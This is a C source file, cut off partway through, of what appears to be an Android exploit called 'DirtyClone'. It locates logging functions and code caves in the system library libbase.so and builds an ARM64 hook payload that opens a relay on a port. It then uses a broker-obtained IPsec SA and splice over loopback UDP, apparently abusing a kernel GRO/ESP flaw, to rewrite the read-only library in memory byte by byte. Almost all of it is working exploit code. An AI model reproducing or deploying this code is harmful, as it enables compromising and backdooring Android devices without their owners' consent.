#define _GNU_SOURCE
#include "dc.h"
#include "gro_iv_tab.h"
#include "payload_core.h"
#include "sa_broker_dex.h"

#include <arpa/inet.h>
#include <elf.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <poll.h>
#include <signal.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define ARM64_NOP 0xD503201Fu
#define ARM64_RET 0xD65F03C0u
#define GRO_DELAY_US 2000

static const char *TARGET_SYMBOLS[] = {
    "_ZN7android4base10LogMessageD2Ev",
    "_ZN7android4base10LogMessageD1Ev",
    "_ZN7android4base10LogMessage7LogLineEPKcjNS0_11LogSeverityES3_S3_",
    NULL
};

static const char *CAVE_SYMBOLS[] = {
    "_ZN7android4base11InitLoggingEPPcONSt3__18functionIFvNS0_5LogIdENS0_11LogSeverityEPKcS8_jS8_EEEONS4_IFvS8_EEE",
    "_ZN13CapturedStdFd5ResetEv",
    "_ZN7android4base17WriteStringToFileERKNSt3__112basic_stringIcNS1_11char_traitsIcEENS1_9allocatorIcEEEES9_jjjb",
    "_ZN3fmt2v76detail9dragonbox10to_decimalIdEENS2_10decimal_fpIT_EES5_",
    "_ZN3fmt2v76detail9dragonbox10to_decimalIfEENS2_10decimal_fpIT_EES5_",
    "_ZN3fmt2v76detail10vformat_toIcEEvRNS1_6bufferIT_EENS0_17basic_string_viewIS4_EENS0_17basic_format_argsINS0_20basic_format_contextINS1_15buffer_appenderINS0_13type_identityIS4_E4typeEEESE_EEEENS1_10locale_refE",
    "_ZN3fmt2v76detail7vformatENS0_17basic_string_viewIcEENS0_11format_argsE",
    NULL
};

static const char *LIBBASE_CANDIDATES[] = {
    "/apex/com.android.base/lib64/libbase.so",
    "/system/lib64/libbase.so",
    NULL
};

static int cpu_has_pac(void) {
    FILE *f = fopen("/proc/cpuinfo", "r");
    if (!f) return 0;
    char line[1024];
    while (fgets(line, sizeof(line), f)) {
        if (strncmp(line, "Features", 8) == 0) {
            fclose(f);
            return (strstr(line, " paca ") || strstr(line, " paca\n")) ? 1 : 0;
        }
    }
    fclose(f);
    return 0;
}

static const char *resolve_libbase_path(void) {
    for (int i = 0; LIBBASE_CANDIDATES[i]; i++) {
        if (access(LIBBASE_CANDIDATES[i], R_OK) == 0)
            return LIBBASE_CANDIDATES[i];
    }
    return "/system/lib64/libbase.so";
}

static uint32_t encode_arm64_b(int32_t offset_bytes) {
    int32_t imm26 = offset_bytes / 4;
    return 0x14000000u | ((uint32_t)imm26 & 0x03FFFFFFu);
}

static uint32_t invert_prologue_insn(uint32_t insn) {
    if ((insn & 0xFFC00000) == 0xA9800000) {
        uint32_t rt  = insn & 0x1F;
        uint32_t rn  = (insn >> 5) & 0x1F;
        uint32_t rt2 = (insn >> 10) & 0x1F;
        int32_t imm7 = (int32_t)((insn >> 15) & 0x7F);
        if (imm7 & 0x40) imm7 -= 0x80;
        return 0xA8800000u | ((uint32_t)((-imm7) & 0x7F) << 15) |
               (rt2 << 10) | (rn << 5) | rt;
    }
    if ((insn & 0xFFC00000) == 0xA9000000)
        return 0xA9400000u | (insn & 0x003FFFFFu);
    if ((insn & 0xFF8003FF) == 0xD10003FF)
        return 0x910003FFu | (((insn >> 10) & 0xFFF) << 10);
    if ((insn & 0xFFC003FF) == 0x910003E0) {
        uint32_t rd = insn & 0x1F;
        return 0x910003E0u | (rd << 5) | 31;
    }
    return ARM64_NOP;
}

static int parse_elf_find_logmessage(const char *path, elf_result_t *result,
                                     int max_slots, int payload_size) {
    memset(result, 0, sizeof(*result));
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        dc_vlog("open(%s): %s", path, strerror(errno));
        return -1;
    }
    struct stat st;
    if (fstat(fd, &st) < 0) {
        close(fd);
        return -1;
    }
    size_t file_size = (size_t)st.st_size;
    void *map = mmap(NULL, file_size, PROT_READ, MAP_PRIVATE, fd, 0);
    if (map == MAP_FAILED) {
        close(fd);
        return -1;
    }
    uint8_t *base = map;
    Elf64_Ehdr *ehdr = (Elf64_Ehdr *)base;
    if (ehdr->e_ident[EI_MAG0] != ELFMAG0 ||
        ehdr->e_ident[EI_MAG1] != ELFMAG1 ||
        ehdr->e_ident[EI_MAG2] != ELFMAG2 ||
        ehdr->e_ident[EI_MAG3] != ELFMAG3 ||
        ehdr->e_ident[EI_CLASS] != ELFCLASS64) {
        munmap(map, file_size);
        close(fd);
        return -1;
    }
    if (ehdr->e_shoff + (uint64_t)ehdr->e_shnum * ehdr->e_shentsize > file_size) {
        munmap(map, file_size);
        close(fd);
        return -1;
    }
    Elf64_Shdr *shdr_table = (Elf64_Shdr *)(base + ehdr->e_shoff);
    Elf64_Shdr *dynsym_shdr = NULL;
    Elf64_Shdr *dynstr_shdr = NULL;
    for (int i = 0; i < ehdr->e_shnum; i++) {
        if (shdr_table[i].sh_type == SHT_DYNSYM) {
            dynsym_shdr = &shdr_table[i];
            if (dynsym_shdr->sh_link < (uint32_t)ehdr->e_shnum)
                dynstr_shdr = &shdr_table[dynsym_shdr->sh_link];
            break;
        }
    }
    if (!dynsym_shdr || !dynstr_shdr ||
        dynsym_shdr->sh_offset + dynsym_shdr->sh_size > file_size ||
        dynstr_shdr->sh_offset + dynstr_shdr->sh_size > file_size) {
        munmap(map, file_size);
        close(fd);
        return -1;
    }
    const char *dynstr = (const char *)(base + dynstr_shdr->sh_offset);
    int sym_count = (int)(dynsym_shdr->sh_size / dynsym_shdr->sh_entsize);
    Elf64_Sym *syms = (Elf64_Sym *)(base + dynsym_shdr->sh_offset);

    int best_score = -1000;
    for (int i = 0; i < sym_count; i++) {
        if (syms[i].st_name == 0 || syms[i].st_value == 0 || syms[i].st_size == 0)
            continue;
        if (syms[i].st_name >= dynstr_shdr->sh_size) continue;
        const char *name = dynstr + syms[i].st_name;
        int prio = -1;
        for (int k = 0; TARGET_SYMBOLS[k]; k++) {
            if (strcmp(name, TARGET_SYMBOLS[k]) == 0) { prio = k; break; }
        }
        if (prio < 0) continue;
        int fits = syms[i].st_size >= (uint64_t)(payload_size + 80);
        int score = (fits ? 100 : 0) - prio;
        if (score > best_score) {
            best_score = score;
            result->func_offset = syms[i].st_value;
            result->func_size = syms[i].st_size;
            result->found = 1;
        }
    }
    if (!result->found) {
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    uint8_t *func_start = base + result->func_offset;
    memcpy(&result->word0, func_start, 4);
    if (result->word0 == 0xD503245F || result->word0 == 0xD503249F ||
        result->word0 == 0xD50324DF || result->word0 == 0xD503233F ||
        result->word0 == 0xD503237F) {
        result->bti_skip = 4;
    }

    result->ret_offset = -1;
    int func_words = (int)(result->func_size / 4);
    for (int w = func_words - 1; w >= 0; w--) {
        uint32_t insn;
        memcpy(&insn, func_start + w * 4, 4);
        if (insn == ARM64_RET) {
            result->ret_offset = w * 4;
            break;
        }
    }
    if (result->ret_offset < 0) {
        for (int w = func_words - 1; w >= 0; w--) {
            uint32_t insn;
            memcpy(&insn, func_start + w * 4, 4);
            if (insn == 0xd65f0bff || insn == 0xd65f0fff) {
                result->ret_offset = w * 4;
                break;
            }
        }
    }
    if (result->ret_offset < 0) {
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    int epi_count = 0;
    for (int w = (result->ret_offset / 4) - 1; w >= 0 && epi_count < max_slots; w--) {
        uint32_t insn;
        memcpy(&insn, func_start + w * 4, 4);
        int is_epi = 0;
        uint32_t opc = (insn >> 22) & 0x3FF;
        if (opc == 0x2A5 || opc == 0x2A7 || opc == 0x2A3) is_epi = 1;
        if ((insn >> 22) == (0xF9400000 >> 22) ||
            (insn & 0xFFE00C00) == 0xF8400C00 ||
            (insn & 0xFFE00C00) == 0xF8400400) is_epi = 1;
        if ((insn & 0xFF0003FF) == 0x910003FF) is_epi = 1;
        if ((insn & 0xFFC003FF) == 0x910003BF) is_epi = 1;
        if (insn == 0xD50323BF || insn == 0xD50323FF) is_epi = 1;
        if (!is_epi) break;
        epi_count++;
    }
    if (epi_count < 2 || epi_count > max_slots) {
        munmap(map, file_size);
        close(fd);
        return -1;
    }
    result->prologue_count = epi_count;
    int pro_off = result->bti_skip;
    int pro_bytes = result->prologue_count * 4;
    if (pro_bytes > (int)sizeof(result->prologue) ||
        result->func_offset + pro_off + pro_bytes > file_size) {
        munmap(map, file_size);
        close(fd);
        return -1;
    }
    memcpy(result->prologue, func_start + pro_off, pro_bytes);
    munmap(map, file_size);
    close(fd);
    return 0;
}

static int find_elf_symbol_offset(int fd, const char *wanted,
                                  off_t *file_offset, size_t *func_size,
                                  uint64_t *symbol_vaddr) {
    Elf64_Ehdr eh;
    if (pread(fd, &eh, sizeof(eh), 0) != (ssize_t)sizeof(eh)) return -EIO;
    if (memcmp(eh.e_ident, ELFMAG, SELFMAG) != 0 ||
        eh.e_ident[EI_CLASS] != ELFCLASS64) return -ENOEXEC;
    if (eh.e_shnum == 0 || eh.e_shoff == 0) return -ENOEXEC;

    Elf64_Phdr *ph = calloc(eh.e_phnum, sizeof(*ph));
    Elf64_Shdr *sh = calloc(eh.e_shnum, sizeof(*sh));
    if (!ph || !sh) { free(ph); free(sh); return -ENOMEM; }
    for (uint16_t i = 0; i < eh.e_phnum; i++) {
        if (pread(fd, &ph[i], sizeof(ph[i]),
                  (off_t)eh.e_phoff + (off_t)i * eh.e_phentsize) !=
            (ssize_t)sizeof(ph[i])) { free(ph); free(sh); return -EIO; }
    }
    for (uint16_t i = 0; i < eh.e_shnum; i++) {
        if (pread(fd, &sh[i], sizeof(sh[i]),
                  (off_t)eh.e_shoff + (off_t)i * eh.e_shentsize) !=
            (ssize_t)sizeof(sh[i])) { free(ph); free(sh); return -EIO; }
    }
    int result = -ENOENT;
    for (uint16_t i = 0; i < eh.e_shnum && result < 0; i++) {
        if (sh[i].sh_type != SHT_DYNSYM || sh[i].sh_entsize < sizeof(Elf64_Sym) ||
            sh[i].sh_link >= eh.e_shnum) continue;
        size_t strsz = (size_t)sh[sh[i].sh_link].sh_size;
        char *strtab = malloc(strsz ? strsz : 1);
        if (!strtab) { result = -ENOMEM; break; }
        if (pread(fd, strtab, strsz, (off_t)sh[sh[i].sh_link].sh_offset) !=
            (ssize_t)strsz) { free(strtab); result = -EIO; break; }
        size_t count = (size_t)(sh[i].sh_size / sh[i].sh_entsize);
        for (size_t j = 0; j < count; j++) {
            Elf64_Sym sym;
            if (pread(fd, &sym, sizeof(sym),
                      (off_t)sh[i].sh_offset + (off_t)j * sh[i].sh_entsize) !=
                (ssize_t)sizeof(sym)) { result = -EIO; break; }
            if (sym.st_name >= strsz || strcmp(strtab + sym.st_name, wanted) != 0)
                continue;
            for (uint16_t k = 0; k < eh.e_phnum; k++) {
                if (ph[k].p_type != PT_LOAD ||
                    sym.st_value < ph[k].p_vaddr ||
                    sym.st_value >= ph[k].p_vaddr + ph[k].p_filesz) continue;
                *file_offset = (off_t)(ph[k].p_offset + (sym.st_value - ph[k].p_vaddr));
                *func_size = (size_t)sym.st_size;
                if (symbol_vaddr) *symbol_vaddr = sym.st_value;
                result = 0;
                break;
            }
            break;
        }
        free(strtab);
    }
    free(ph);
    free(sh);
    return result;
}

static int skip_aarch64_landing_pad(int fd, off_t *file_offset,
                                    size_t *func_size, uint64_t *symbol_vaddr) {
    for (int i = 0; i < 2; i++) {
        uint32_t insn = 0;
        if (pread(fd, &insn, sizeof(insn), *file_offset) != (ssize_t)sizeof(insn))
            return -EIO;
        switch (insn) {
        case 0xd503233fU: case 0xd503237fU: case 0xd503241fU:
        case 0xd503245fU: case 0xd503249fU: case 0xd50324dfU:
            *file_offset += 4;
            *symbol_vaddr += 4;
            if (*func_size >= 4) *func_size -= 4;
            continue;
        default:
            return 0;
        }
    }
    return 0;
}

static int patch_port_string(uint8_t *core, size_t core_len, uint32_t port) {
    static const char key[] = "DC_PORT=0x";
    size_t klen = sizeof(key) - 1;
    for (size_t i = 0; i + klen + 8 <= core_len; i++) {
        if (memcmp(core + i, key, klen) == 0) {
            char hex[9];
            snprintf(hex, sizeof(hex), "%08x", port);
            memcpy(core + i + klen, hex, 8);
            return 0;
        }
    }
    return -1;
}

static int build_payload(uint32_t port, uint32_t flags,
                         const elf_result_t *elf,
                         uint8_t **out, size_t *out_len) {
    int pro = elf->prologue_count;
    if (pro < 1 || pro > 7) return -1;
    size_t core_len = payload_core_bin_len;
    size_t final_size = (size_t)pro * 8 + core_len + 4;
    uint8_t *p = calloc(1, final_size);
    if (!p) return -1;
    memcpy(p, elf->prologue, (size_t)pro * 4);
    memcpy(p + (size_t)pro * 4, payload_core_bin, core_len);
    uint8_t *core = p + (size_t)pro * 4;
    memcpy(core + 8, &port, 4);
    memcpy(core + 12, &flags, 4);
    if (patch_port_string(core, core_len, port) < 0) {
        free(p);
        return -1;
    }
    for (int i = 0; i < pro; i++) {
        uint32_t insn, inv;
        memcpy(&insn, elf->prologue + (pro - 1 - i) * 4, 4);
        inv = invert_prologue_insn(insn);
        memcpy(p + (size_t)pro * 4 + core_len + (size_t)i * 4, &inv, 4);
    }
    uint32_t ret = ARM64_RET;
    if (elf->word0 == 0xD503233F && cpu_has_pac()) ret = 0xD65F0BFFu;
    else if (elf->word0 == 0xD503237F && cpu_has_pac()) ret = 0xD65F0FFFu;
    memcpy(p + final_size - 4, &ret, 4);
    *out = p;
    *out_len = final_size;
    return 0;
}

static int find_cave(int fd, off_t hook_off, size_t final_size, long ps,
                     off_t *out_off, uint64_t *out_va, size_t *out_size) {
    off_t hook_page = hook_off & ~(off_t)(ps - 1);
    for (int i = 0; CAVE_SYMBOLS[i]; i++) {
        off_t off = 0;
        size_t size = 0;
        uint64_t va = 0;
        if (find_elf_symbol_offset(fd, CAVE_SYMBOLS[i], &off, &size, &va) != 0)
            continue;
        if (skip_aarch64_landing_pad(fd, &off, &size, &va) != 0)
            continue;
        off_t page = off & ~(off_t)(ps - 1);
        size_t tail = (size_t)(ps - (off - page));
        if (tail < final_size) {
            off_t next = page + ps;
            off_t delta = next - off;
            if (delta <= 0 || (uint64_t)delta >= size ||
                size - (size_t)delta < final_size)
                continue;
            off = next;
            va += (uint64_t)delta;
            size -= (size_t)delta;
            page = next;
            tail = (size_t)ps;
        }
        if (size < final_size || tail < final_size) continue;
        if (page == hook_page) continue;
        *out_off = off;
        *out_va = va;
        *out_size = size;
        dc_vlog("cave %s off=0x%lx va=0x%llx size=%zu",
                CAVE_SYMBOLS[i], (long)off, (unsigned long long)va, size);
        return 0;
    }
    return -1;
}

int dc_detect_state(dc_state_t *st) {
    memset(st, 0, sizeof(*st));
    const char *libbase = resolve_libbase_path();
    snprintf(st->libbase, sizeof(st->libbase), "%s", libbase);
    if (parse_elf_find_logmessage(libbase, &st->elf, 8, 0) < 0) {
        snprintf(st->detail, sizeof(st->detail), "cannot parse libbase %s", libbase);
        st->kind = STATE_ERROR;
        return -1;
    }
    st->hook_off = (off_t)(st->elf.func_offset + (uint64_t)st->elf.bti_skip);
    st->hook_va = (uint64_t)st->hook_off;

    int fd = open(libbase, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        snprintf(st->detail, sizeof(st->detail), "open %s: %s", libbase, strerror(errno));
        st->kind = STATE_ERROR;
        return -1;
    }
    struct stat fst;
    if (fstat(fd, &fst) < 0) {
        close(fd);
        snprintf(st->detail, sizeof(st->detail), "fstat: %s", strerror(errno));
        st->kind = STATE_ERROR;
        return -1;
    }
    uint32_t hook_insn = 0;
    if (pread(fd, &hook_insn, 4, st->hook_off) != 4) {
        close(fd);
        snprintf(st->detail, sizeof(st->detail), "cannot read hook");
        st->kind = STATE_ERROR;
        return -1;
    }
    dc_vlog("hook entry at 0x%lx: 0x%08x", (long)st->hook_off, hook_insn);
    if ((hook_insn & 0xFC000000u) != 0x14000000u) {
        close(fd);
        st->kind = STATE_ORIGINAL;
        return 0;
    }
    int32_t imm26 = (int32_t)(hook_insn & 0x03FFFFFFu);
    if (imm26 & 0x02000000) imm26 |= ~0x03FFFFFF;
    int64_t off = (int64_t)imm26 * 4;
    int64_t target = (int64_t)st->hook_va + off;
    if (target < 0 || (uint64_t)target + 32 > (uint64_t)fst.st_size ||
        (target & 3) != 0) {
        close(fd);
        snprintf(st->detail, sizeof(st->detail),
                 "hook branch target 0x%llx outside libbase", (unsigned long long)target);
        st->kind = STATE_CORRUPT;
        return -1;
    }
    st->cave_off = (off_t)target;
    if (st->elf.prologue_count < 1 || st->elf.prologue_count > 7) {
        close(fd);
        snprintf(st->detail, sizeof(st->detail), "bad relay prologue count");
        st->kind = STATE_CORRUPT;
        return -1;
    }
    size_t core_off = (size_t)st->elf.prologue_count * 4;
    if (pread(fd, st->elf.prologue, core_off, st->cave_off) != (ssize_t)core_off) {
        close(fd);
        snprintf(st->detail, sizeof(st->detail), "cannot read relay prologue");
        st->kind = STATE_CORRUPT;
        return -1;
    }
    uint8_t magic[4] = {0};
    if (pread(fd, magic, 4, st->cave_off + (off_t)core_off + 4) != 4 ||
        memcmp(magic, "DCCF", 4) != 0) {
        close(fd);
        snprintf(st->detail, sizeof(st->detail),
                 "hook branch does not point to a DirtyClone relay");
        st->kind = STATE_CORRUPT;
        return -1;
    }
    uint32_t port = 0, flags = 0;
    if (pread(fd, &port, 4, st->cave_off + (off_t)core_off + 8) != 4 ||
        pread(fd, &flags, 4, st->cave_off + (off_t)core_off + 12) != 4) {
        close(fd);
        snprintf(st->detail, sizeof(st->detail), "cannot read relay config");
        st->kind = STATE_CORRUPT;
        return -1;
    }
    uint8_t *expected = NULL;
    size_t expected_len = 0;
    if (build_payload(port, flags, &st->elf, &expected, &expected_len) < 0) {
        close(fd);
        snprintf(st->detail, sizeof(st->detail), "cannot build expected relay");
        st->kind = STATE_ERROR;
        return -1;
    }
    uint8_t *actual = malloc(expected_len);
    int ok = actual && pread(fd, actual, expected_len, st->cave_off) == (ssize_t)expected_len &&
             memcmp(actual, expected, expected_len) == 0;
    free(actual);
    free(expected);
    close(fd);
    if (!ok) {
        snprintf(st->detail, sizeof(st->detail),
                 "hook branch target cave does not match the expected relay");
        st->kind = STATE_CORRUPT;
        return -1;
    }
    st->port = port;
    st->flags = flags;
    st->kind = STATE_PATCHED;
    return 0;
}

/* ── SA broker ─────────────────────────────────────────────────────────── */

typedef struct {
    pid_t pid;
    int in_fd;
    int out_fd;
    int err_fd;
    int encap_port;
    uint32_t spi;
    int sender_port;
    char dex_path[PATH_MAX];
    int ok;
} sa_broker_t;

static int write_dex_temp(char *path, size_t path_sz) {
    const char *dirs[4];
    int nd = 0;
    const char *tmp = getenv("TMPDIR");
    if (tmp && *tmp) dirs[nd++] = tmp;
    dirs[nd++] = "/tmp";
    dirs[nd++] = "/data/local/tmp";
    dirs[nd++] = ".";
    for (int i = 0; i < nd; i++) {
        if (access(dirs[i], W_OK | X_OK) != 0) continue;
        if (snprintf(path, path_sz, "%s/dcbroker.XXXXXX", dirs[i]) >= (int)path_sz)
            continue;
        int fd = mkstemp(path);
        if (fd < 0) continue;
        if (dc_write_all(fd, sa_broker_dex, sa_broker_dex_len) < 0) {
            close(fd);
            unlink(path);
            continue;
        }
        fchmod(fd, 0444);
        close(fd);
        return 0;
    }
    return -1;
}

static int sa_start(sa_broker_t *sa) {
    memset(sa, 0, sizeof(*sa));
    sa->in_fd = sa->out_fd = sa->err_fd = -1;
    if (write_dex_temp(sa->dex_path, sizeof(sa->dex_path)) < 0) {
        dc_warn("cannot extract sa broker dex to a temp file");
        return -1;
    }
    int pin[2], pout[2], perr[2];
    if (pipe2(pin, O_CLOEXEC) < 0) goto fail;
    if (pipe2(pout, O_CLOEXEC) < 0) { close(pin[0]); close(pin[1]); goto fail; }
    if (pipe2(perr, O_CLOEXEC) < 0) {
        close(pin[0]); close(pin[1]);
        close(pout[0]); close(pout[1]);
        goto fail;
    }
    pid_t pid = fork();
    if (pid < 0) {
        close(pin[0]); close(pin[1]);
        close(pout[0]); close(pout[1]);
        close(perr[0]); close(perr[1]);
        goto fail;
    }
    if (pid == 0) {
        dup2(pin[0], 0);
        dup2(pout[1], 1);
        dup2(perr[1], 2);
        close(pin[0]); close(pin[1]);
        close(pout[0]); close(pout[1]);
        close(perr[0]); close(perr[1]);
        setenv("CLASSPATH", sa->dex_path, 1);
        setenv("ANDROID_ROOT", "/system", 0);
        setenv("ANDROID_DATA", "/data", 0);
        setenv("ANDROID_ART_ROOT", "/apex/com.android.art", 0);
        setenv("ANDROID_I18N_ROOT", "/apex/com.android.i18n", 0);
        setenv("ANDROID_TZDATA_ROOT", "/apex/com.android.tzdata", 0);
        execl("/system/bin/app_process", "app_process", "/system/bin", "SaBroker", (char *)NULL);
        _exit(127);
    }
    close(pin[0]);
    close(pout[1]);
    close(perr[1]);
    sa->pid = pid;
    sa->in_fd = pin[1];
    sa->out_fd = pout[0];
    sa->err_fd = perr[0];

    char line[512];
    size_t lpos = 0;
    struct timespec start, now;
    clock_gettime(CLOCK_MONOTONIC, &start);
    int got = 0;
    while (!got) {
        struct pollfd pfd = { sa->out_fd, POLLIN, 0 };
        int pr = poll(&pfd, 1, 200);
        if (pr > 0) {
            char c;
            ssize_t n = read(sa->out_fd, &c, 1);
            if (n <= 0) break;
            if (c == '\n') {
                line[lpos] = '\0';
                dc_vlog("broker: %s", line);
                int p, sp, snd;
                if (sscanf(line, "DC_SA port=%d spi=%x sender=%d", &p, &sp, &snd) == 3) {
                    sa->encap_port = p;
                    sa->spi = (uint32_t)sp;
                    sa->sender_port = snd;
                    got = 1;
                }
                lpos = 0;
            } else if (lpos + 1 < sizeof(line)) {
                line[lpos++] = c;
            }
        }
        clock_gettime(CLOCK_MONOTONIC, &now);
        long elapsed = (long)(now.tv_sec - start.tv_sec) * 1000L +
                       (long)(now.tv_nsec - start.tv_nsec) / 1000000L;
        if (elapsed > 15000) break;
    }
    if (!got) {
        char err[512] = {0};
        struct pollfd pfd = { sa->err_fd, POLLIN, 0 };
        if (poll(&pfd, 1, 100) > 0) {
            ssize_t n = read(sa->err_fd, err, sizeof(err) - 1);
            if (n > 0) err[n] = '\0';
        }
        dc_warn("sa broker failed: %s", err[0] ? err : "no DC_SA response");
        close(sa->in_fd); sa->in_fd = -1;
        close(sa->out_fd); sa->out_fd = -1;
        close(sa->err_fd); sa->err_fd = -1;
        kill(pid, SIGKILL);
        int st;
        while (waitpid(pid, &st, 0) < 0 && errno == EINTR) {}
        unlink(sa->dex_path);
        return -1;
    }
    sa->ok = 1;
    dc_vlog("SA port=%d spi=%08x sender=%d", sa->encap_port, sa->spi, sa->sender_port);
    return 0;
fail:
    unlink(sa->dex_path);
    return -1;
}

static void sa_stop(sa_broker_t *sa) {
    if (!sa->ok && sa->pid <= 0) return;
    if (sa->in_fd >= 0) { close(sa->in_fd); sa->in_fd = -1; }
    if (sa->pid > 0) {
        int status = 0;
        int done = 0;
        for (int i = 0; i < 40; i++) {
            pid_t r = waitpid(sa->pid, &status, WNOHANG);
            if (r == sa->pid) { done = 1; break; }
            if (r < 0) { done = 1; break; }
            usleep(50000);
        }
        if (!done) {
            kill(sa->pid, SIGTERM);
            for (int i = 0; i < 20; i++) {
                pid_t r = waitpid(sa->pid, &status, WNOHANG);
                if (r == sa->pid || r < 0) { done = 1; break; }
                usleep(50000);
            }
            if (!done) {
                kill(sa->pid, SIGKILL);
                while (waitpid(sa->pid, &status, 0) < 0 && errno == EINTR) {}
            }
        }
        sa->pid = -1;
    }
    if (sa->out_fd >= 0) { close(sa->out_fd); sa->out_fd = -1; }
    if (sa->err_fd >= 0) { close(sa->err_fd); sa->err_fd = -1; }
    if (sa->dex_path[0]) { unlink(sa->dex_path); sa->dex_path[0] = '\0'; }
    sa->ok = 0;
}

/* ── GRO writer ────────────────────────────────────────────────────────── */

static int create_writer_socket(int encap_port, int sender_port) {
    int sock = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
    if (sock < 0) return -1;
    int opt = 1;
    setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in src;
    memset(&src, 0, sizeof(src));
    src.sin_family = AF_INET;
    src.sin_port = htons((uint16_t)sender_port);
    src.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (sender_port > 0 && bind(sock, (struct sockaddr *)&src, sizeof(src)) < 0)
        dc_vlog("bind sender port %d: %s", sender_port, strerror(errno));
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port = htons((uint16_t)encap_port);
    dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (connect(sock, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        close(sock);
        return -1;
    }
    return sock;
}

static uint32_t g_writer_spi;

static int gro_write_byte(int fd, int sock, off_t off, unsigned char desired,
                          uint32_t seq, long ps) {
    unsigned char cur = 0;
    if (pread(fd, &cur, 1, off) != 1) return -errno;
    unsigned char ks = (unsigned char)(cur ^ desired);
    uint16_t nonce = GRO_IV_TAB[ks];

    uint32_t spi_n = htonl(g_writer_spi);
    uint32_t sq = htonl(seq);
    uint8_t hdr[16];
    memset(hdr, 0, sizeof(hdr));
    memcpy(hdr, &spi_n, 4);
    memcpy(hdr + 4, &sq, 4);
    hdr[14] = (uint8_t)(nonce >> 8);
    hdr[15] = (uint8_t)(nonce & 0xff);

    if (send(sock, hdr, sizeof(hdr), MSG_MORE) != (ssize_t)sizeof(hdr))
        return -errno;
    int pp[2];
    if (pipe2(pp, O_CLOEXEC) < 0) return -errno;
    size_t len = (size_t)ps - ((size_t)off & (size_t)(ps - 1));
    loff_t o = (loff_t)off;
    ssize_t n1 = splice(fd, &o, pp[1], NULL, len, SPLICE_F_MOVE);
    ssize_t n2 = splice(pp[0], NULL, sock, NULL, len, SPLICE_F_MOVE | SPLICE_F_MORE);
    uint8_t trail[18];
    memset(trail, 0, sizeof(trail));
    trail[1] = 17;
    ssize_t n3 = send(sock, trail, sizeof(trail), 0);
    close(pp[0]);
    close(pp[1]);
    if (n1 < 0 || n2 < 0 || n3 != (ssize_t)sizeof(trail)) return -EIO;
    return 0;
}

static int restore_tail(int fd, int sock, off_t off, const uint8_t *orig,
                        size_t len, uint32_t *seq, long ps) {
    int fails = 0;
    for (size_t i = 0; i < len; i++) {
        if (gro_write_byte(fd, sock, off + (off_t)i, orig[i], ++(*seq), ps) < 0)
            fails++;
        usleep(GRO_DELAY_US);
    }
    return fails;
}

static int verify_tail(int fd, off_t off, const uint8_t *expected, size_t len) {
    uint8_t *buf = malloc(len);
    if (!buf) return -1;
    int ok = pread(fd, buf, len, off) == (ssize_t)len &&
             memcmp(buf, expected, len) == 0;
    free(buf);
    return ok ? 0 : -1;
}

static uint8_t *make_snapshot(const char *path, off_t hook_off,
                              const uint8_t *hook, size_t hook_len,
                              off_t cave_off, const uint8_t *cave, size_t cave_len,
                              size_t *out_len) {
    size_t path_len = strlen(path) + 1;
    size_t blob_len = hook_len + cave_len;
    size_t total = sizeof(struct snap_hdr) + path_len + blob_len;
    uint8_t *blob = malloc(total);
    if (!blob) return NULL;
    struct snap_hdr h;
    memset(&h, 0, sizeof(h));
    h.magic = SNAP_MAGIC;
    h.version = SNAP_VERSION;
    h.hook_off = (uint32_t)hook_off;
    h.hook_len = (uint32_t)hook_len;
    h.cave_off = (uint32_t)cave_off;
    h.cave_len = (uint32_t)cave_len;
    h.path_len = (uint32_t)path_len;
    h.blob_len = (uint32_t)blob_len;
    memcpy(blob, &h, sizeof(h));
    memcpy(blob + sizeof(h), path, path_len);
    memcpy(blob + sizeof(h) + path_len, hook, hook_len);
    memcpy(blob + sizeof(h) + path_len + hook_len, cave, cave_len);
    *out_len = total;
    return blob;
}

static int parse_snapshot(const dc_state_t *st, const uint8_t *blob, size_t len,
                          const uint8_t **hook, size_t *hook_len,
                          const uint8_t **cave, size_t *cave_len) {
    if (!blob || len < sizeof(struct snap_hdr)) return -1;
    struct snap_hdr h;
    memcpy(&h, blob, sizeof(h));
    if (h.magic != SNAP_MAGIC || h.version != SNAP_VERSION) return -1;
    long ps = sysconf(_SC_PAGESIZE);
    size_t ehook = (size_t)(ps - (st->hook_off & (off_t)(ps - 1)));
    size_t ecave = (size_t)(ps - (st->cave_off & (off_t)(ps - 1)));
    if (h.hook_off != (uint32_t)st->hook_off || h.cave_off != (uint32_t)st->cave_off ||
        h.hook_len != ehook || h.cave_len != ecave ||
        h.blob_len != h.hook_len + h.cave_len) return -1;
    if (h.path_len != strlen(st->libbase) + 1) return -1;
    if (sizeof(h) + (size_t)h.path_len + (size_t)h.blob_len != len) return -1;
    const char *path = (const char *)(blob + sizeof(h));
    if (strcmp(path, st->libbase) != 0) return -1;
    *hook = blob + sizeof(h) + h.path_len;
    *hook_len = h.hook_len;
    *cave = *hook + h.hook_len;
    *cave_len = h.cave_len;
    size_t pro_bytes = (size_t)st->elf.prologue_count * 4;
    if (st->elf.prologue_count < 1 || pro_bytes > *hook_len ||
        memcmp(*hook, st->elf.prologue, pro_bytes) != 0)
        return -1;
    return 0;
}

int dc_install_patch(dc_state_t *st, int port, int selinux,
                     uint8_t **snap_blob, size_t *snap_len) {
    *snap_blob = NULL;
    *snap_len = 0;
    long ps = sysconf(_SC_PAGESIZE);
    if (ps <= 0) ps = 4096;

    uint8_t *payload = NULL;
    size_t payload_len = 0;
    if (build_payload((uint32_t)port, selinux ? 1u : 0u, &st->elf,
                      &payload, &payload_len) < 0) {
        dc_warn("cannot build relay payload");
        return -1;
    }

    int fd = open(st->libbase, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        dc_warn("open %s: %s", st->libbase, strerror(errno));
